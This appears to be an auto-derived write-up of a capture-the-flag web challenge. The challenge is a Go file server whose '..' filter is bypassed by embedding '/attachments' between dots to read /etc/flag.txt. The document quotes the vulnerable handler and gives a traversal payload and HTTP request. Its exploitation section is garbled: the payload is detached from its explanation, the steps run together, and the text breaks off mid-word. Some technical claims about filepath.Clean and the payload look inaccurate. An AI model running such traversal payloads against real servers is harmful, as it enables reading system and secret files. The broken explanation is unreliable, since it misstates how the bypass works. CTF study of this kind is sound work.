# secure email attachments

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-CB47038A17E78419`
> Repository: WheeledCord/DownUnderCTF-2025-Writeup
> Original path: secure_email_attachments/WRITEUP.md
> Source: https://github.com/WheeledCord/DownUnderCTF-2025-Writeup/blob/0b5d25fadda7a8e17ec3c153c3a66d22c721fab7/secure_email_attachments/WRITEUP.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: web_exploitation

**Category:** `web_exploitation`
**Subcategory:** `path_traversal`
**Platform:** Unknown
**Difficulty:** 

## Description

secure-email-attachments ========================== this is a path traversal challenge with go. we need to read /etc/flag.txt from a web server that's supposed to only serve files from an attachments directory.

## Concept

there are two issues: 1. filepath.Clean doesn't actually "clean" paths that don't start with / - misleading name 2. the strings.ReplaceAll(p, "/attachments", "") happens after the .. check but before path cleaning so we can bypass the .. filter by embedding /attachments between the dots in our path traversal.

## Objective

Reproduce the documented solution for secure email attachments and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- the challenge
- exploitation

## Tools

strings, file

## Phases

### analysis: the challenge

we get a secure_email_attachments.zip with a go web server. looking at the main.go: the server serves files from ./attachments directory but has some filtering.

```go
r.GET("/*path", func(c *gin.Context) {
    p := c.Param("path")
    if strings.Contains(p, "..") {
        c.AbortWithStatus(400)
        c.String(400, "URL path cannot contain \"..\"")
        return
    }
    // Some people were confused and were putting /attachments in the URLs. This fixes that
    cleanPath := filepath.Join("./attachments", filepath.Clean(strings.ReplaceAll(p, "/attachments", "")))
    http.ServeFile(c.Writer, c.Request, cleanPath)
})
```

### exploitation: exploitation

instead of ../../../etc/flag.txt (which gets blocked), we use: here's what happens: 1. initial check: no .. found, passes validation 2. replacement: removes /attachments, becomes ../../../etc/flag.txt 3. filepath.Clean: doesn't clean it because it doesn't start with / 4. filepath.Join: creates ./attachments/../../../etc/flag.txt 5. server resolves to /etc/flag.txt request: flag: <REDACTED_FLAG> classic go mistake. filepath.Clean sounds like it sanit

```bash
./attachments./attachments./attachments/./attachments./attachments/etc/flag.txt
```

**Expected:** GET /attachments./attachments./attachments/./attachments./attachments/etc/flag.txt HTTP/1.1
Host: 127.0.0.1:1337

## Source

- Repository: `WheeledCord/DownUnderCTF-2025-Writeup`
- Path: `secure_email_attachments/WRITEUP.md`
- Commit: `0b5d25fadda7a8e17ec3c153c3a66d22c721fab7`
- URL: https://github.com/WheeledCord/DownUnderCTF-2025-Writeup/blob/0b5d25fadda7a8e17ec3c153c3a66d22c721fab7/secure_email_attachments/WRITEUP.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
